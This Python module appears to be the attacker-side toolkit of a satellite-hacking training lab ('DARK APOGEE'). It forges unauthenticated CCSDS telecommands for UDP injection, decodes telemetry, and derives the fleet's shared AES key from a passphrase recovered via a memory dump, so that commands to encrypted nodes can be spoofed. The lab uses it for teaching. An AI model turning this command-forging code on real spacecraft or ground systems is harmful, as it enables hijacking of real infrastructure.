"""
DARK APOGEE — attacker-side CCSDS toolkit (shipped to the Kali box at ~/ccsds.py).

Self-contained so every guide in solution/ can just:

    from ccsds import build_tc, decode_tm, derive_key, build_tc_enc, decode_tm_enc

It bundles three things the walkthrough needs:
  1. A Scapy CCSDSHeader layer + build_tc()/decode_tm() for the PLAINTEXT path (sat-alpha),
     identical in spirit to ORBITAL-EXPLOIT's attacks/ccsds_scapy.py.
  2. derive_key() + encrypt/decrypt envelope helpers for the ENCRYPTED fleet nodes
     (sat-bravo / sat-charlie) — same PBKDF2/AES construction the firmware uses.
  3. APID-range decoding, so decode_tm() tells you which spacecraft (alpha/bravo/charlie)
     a telemetry packet came from.

Nothing here authenticates anything — that is the entire point of the lab.
"""
import struct
import time
from Crypto.Protocol.KDF import PBKDF2
from Crypto.Hash import SHA256
from Crypto.Cipher import AES

# Scapy is OPTIONAL. build_tc()/decode_tm() use pure struct, so this toolkit runs on any
# host with python3 + pycryptodome (the Kali box, the jump-host foothold, the rooted relay) —
# no raw sockets or scapy needed to inject or dump (plain socket.sendto is enough). If scapy
# IS present (it is on the Kali box), a CCSDSHeader layer is exposed for sniff()/send() users.
try:
    from scapy.all import Packet, BitField, ShortField  # noqa: F401
    _HAVE_SCAPY = True
except Exception:  # pragma: no cover
    _HAVE_SCAPY = False

# ── APID map (matches shared/ccsds.py on the spacecraft) ──────────
APID_BASE = {"alpha": 0x100, "bravo": 0x200, "charlie": 0x300}
OFF_HK, OFF_POS, OFF_ATT = 0x01, 0x02, 0x03
APID_TC = 0x064
MODE_NAMES = {0: "NOMINAL", 1: "SAFE", 2: "EMERGENCY"}

# ── Fleet crypto parameters (identical to firmware/crypto.py) ─────
SALT       = b"DARKAPOGEE-SALT"
ITERATIONS = 100_000
NULL_IV    = b"\x00" * 16


def sat_from_apid(apid: int):
    base = apid & 0xF00
    off  = apid & 0x0FF
    sat = {0x100: "alpha", 0x200: "bravo", 0x300: "charlie"}.get(base)
    typ = {OFF_HK: "HK", OFF_POS: "POS", OFF_ATT: "ATT"}.get(off)
    return sat, typ


def crc16_ccitt(data: bytes) -> int:
    """CRC-16/CCITT-FALSE (poly=0x1021, init=0xFFFF). Error detection only — says
    nothing about WHO sent the packet, which is the whole finding of command injection."""
    crc = 0xFFFF
    for byte in data:
        crc ^= byte << 8
        for _ in range(8):
            crc = ((crc << 1) ^ 0x1021) & 0xFFFF if crc & 0x8000 else (crc << 1) & 0xFFFF
    return crc


# ── CCSDS primary header (6 bytes) — pure struct, matches shared/ccsds.py ─────────
def _build_primary_header(apid: int, pkt_type: int, seq_count: int, data_len: int) -> bytes:
    w0 = (0b000 << 13) | (pkt_type << 12) | (0b1 << 11) | (apid & 0x7FF)
    w1 = (0b11 << 14) | (seq_count & 0x3FFF)
    return struct.pack(">HHH", w0, w1, data_len - 1)


def _parse_primary_header(data: bytes) -> dict:
    w0, w1, w2 = struct.unpack(">HHH", data[:6])
    return {"pkt_type": (w0 >> 12) & 0x1, "apid": w0 & 0x7FF, "seq_count": w1 & 0x3FFF}


# ── Optional Scapy layer (only if scapy is installed, e.g. on the Kali box) ────────
if _HAVE_SCAPY:
    class CCSDSHeader(Packet):
        name = "CCSDSPrimaryHeader"
        fields_desc = [
            BitField("version", 0, 3),
            BitField("pkt_type", 0, 1),      # 0 = TM, 1 = TC
            BitField("sec_hdr_flag", 1, 1),
            BitField("apid", OFF_HK, 11),
            BitField("seq_flags", 0b11, 2),
            BitField("seq_count", 0, 14),
            ShortField("data_len", 0),       # bytes after this header, minus 1
        ]


def build_tc(seq: int, fn_code: int, args: bytes = b"", ts_ms: int = None) -> bytes:
    """Build one complete PLAINTEXT CCSDS telecommand: header + secondary header +
    fn_code + args + CRC-16. Hand it to a plain UDP socket (socket.sendto) aimed at
    sat-alpha's TC uplink, or to Scapy's send(). No signature, no auth token — the
    satellite asks for none."""
    if ts_ms is None:
        ts_ms = int(time.time() * 1000) & 0xFFFFFFFFFFFFFFFF
    payload = struct.pack(">Q", ts_ms) + bytes([fn_code]) + args
    hdr = _build_primary_header(APID_TC, 1, seq, len(payload) + 2)
    body = hdr + payload
    return body + struct.pack(">H", crc16_ccitt(body))


def decode_tm(raw: bytes) -> dict:
    """Decode one PLAINTEXT telemetry packet. Returns a dict including `sat`
    (alpha/bravo/charlie) and `stream` (HK/POS/ATT) derived from the APID."""
    hdr = _parse_primary_header(raw)
    sat, stream = sat_from_apid(hdr["apid"])
    out = {"apid": hdr["apid"], "seq": hdr["seq_count"], "sat": sat, "stream": stream,
           "type": "TC" if hdr["pkt_type"] else "TM"}
    body = raw[6:]   # 8B timestamp + subsystem payload + 2B CRC
    off = hdr["apid"] & 0x0FF
    if off == OFF_HK and len(raw) >= 31:
        (mode, soc, bat_mv, temp_ds, bus_mv, bus_ma,
         in_sun, flags, rail_mask, solar_dw) = struct.unpack(">BBHhHHBBBH", body[8:23])
        out.update(mode=mode, mode_name=MODE_NAMES.get(mode, "?"), battery_soc=soc,
                   battery_v=bat_mv / 1000.0, temperature_c=temp_ds / 10.0,
                   bus_v=bus_mv / 1000.0, bus_a=bus_ma / 1000.0, in_sunlight=bool(in_sun),
                   solar_w=solar_dw / 10.0, rails=[bool(rail_mask & (1 << i)) for i in range(3)])
    elif off == OFF_POS and len(raw) >= 40:
        lat, lon, alt, vx, vy, vz = struct.unpack(">ffffff", body[8:32])
        out.update(lat=lat, lon=lon, alt=alt, speed=(vx**2 + vy**2 + vz**2) ** 0.5)
    elif off == OFF_ATT and len(raw) >= 28:
        roll, pitch, yaw = struct.unpack(">fff", body[8:20])
        out.update(roll=roll, pitch=pitch, yaw=yaw)
    return out


# ══════════════════════════════════════════════════════════════════
#  Encrypted fleet nodes (bravo / charlie)
# ══════════════════════════════════════════════════════════════════
def derive_key(passphrase: str) -> bytes:
    """PBKDF2-HMAC-SHA256 → 16-byte AES key. Feed it the passphrase you recovered from
    alpha's MEMORY_DUMP (0x2000) and you get the SAME key bravo and charlie use."""
    if isinstance(passphrase, bytes):
        passphrase = passphrase.decode()
    return PBKDF2(passphrase, SALT, dkLen=16, count=ITERATIONS, hmac_hash_module=SHA256)


def encrypt_env(key: bytes, data: bytes) -> bytes:
    pad = 16 - (len(data) % 16)
    return AES.new(key, AES.MODE_CBC, iv=NULL_IV).encrypt(data + bytes([pad] * pad))


def decrypt_env(key: bytes, data: bytes) -> bytes:
    if not data or len(data) % 16 != 0:
        return b""
    plain = AES.new(key, AES.MODE_CBC, iv=NULL_IV).decrypt(data)
    pad = plain[-1] if plain else 0
    return plain[:-pad] if 1 <= pad <= 16 else plain


def build_tc_enc(key: bytes, seq: int, fn_code: int, args: bytes = b"") -> bytes:
    """Build a telecommand for an ENCRYPTED node (bravo/charlie): same bytes as build_tc(),
    then wrapped in the fleet AES envelope. Send the result at the sat's TC uplink."""
    return encrypt_env(key, build_tc(seq, fn_code, args))


def decode_tm_enc(key: bytes, raw: bytes) -> dict:
    """Decrypt an ENCRYPTED telemetry blob (bravo/charlie) then decode it."""
    dec = decrypt_env(key, raw)
    if not dec:
        return {"error": "undecryptable (wrong key?)"}
    return decode_tm(dec)
